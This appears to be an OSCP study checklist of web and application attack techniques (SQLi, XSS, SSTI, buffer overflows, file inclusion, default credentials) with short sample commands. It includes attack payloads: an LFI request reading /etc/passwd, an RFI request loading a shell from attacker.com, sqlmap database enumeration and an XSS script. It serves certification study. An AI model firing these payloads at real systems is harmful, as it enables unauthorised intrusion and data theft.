# Web and Application Exploitation Techniques

## SQL Injection (SQLi)
- [ ] **Types**  
  - Union-based SQLi
  - Error-based SQLi
  - Blind SQLi (boolean-based, time-based)
- [ ] **Legal Tools (Allowed in OSCP)**  
  - `sqlmap`:  
    ```bash
    sqlmap -u "http://example.com/vuln" --dbs
    ```
  - Burp Suite Intruder: Use for manual payload injection.

---

## Cross-Site Scripting (XSS)
- [ ] **Types**  
  - Stored XSS
  - Reflected XSS
  - DOM-based XSS
- [ ] **Legal Tools (Allowed in OSCP)**  
  - Burp Suite (for payload crafting and testing).
  - Manual testing with XSS payloads:  
    ```html
    <script>alert('XSS')</script>
    ```

---

## Server-Side Template Injection (SSTI)
- [ ] **Template Engines**  
  - Jinja2, Twig, ERB, and others.
- [ ] **Legal Tools (Allowed in OSCP)**  
  - Payload crafting using `PayloadAllTheThings` references.
  - Test payloads manually in input fields:  
    ```python
    {{7*7}}
    ```

---

## Buffer Overflows
- [ ] **Types**  
  - Stack-based Buffer Overflow
  - Heap-based Buffer Overflow
- [ ] **Legal Tools (Allowed in OSCP)**  
  - GDB for debugging:  
    ```bash
    gdb vulnerable_program
    ```
  - `pwntools` for exploit development:  
    ```python
    from pwn import *
    ```

---

## Local File Inclusion (LFI)
- [ ] **Legal Tools (Allowed in OSCP)**  
  - Burp Suite Repeater for manual testing.
  - `curl` for testing file inclusion:  
    ```bash
    curl http://example.com/index.php?page=../../../../etc/passwd
    ```

---

## Remote File Inclusion (RFI)
- [ ] **Legal Tools (Allowed in OSCP)**  
  - Burp Suite Repeater for manual testing.
  - `curl` for testing file inclusion:  
    ```bash
    curl http://example.com/index.php?page=http://attacker.com/shell.txt
    ```

---

## Default Credential Exploitation
- [ ] **Research Default Credentials**  
  - Check public sources like default credential databases.
- [ ] **Test Default Credentials**  
  - Use services like SSH, MySQL, or web admin panels:  
    ```bash
    ssh admin@target
    mysql -u root -p
    ```


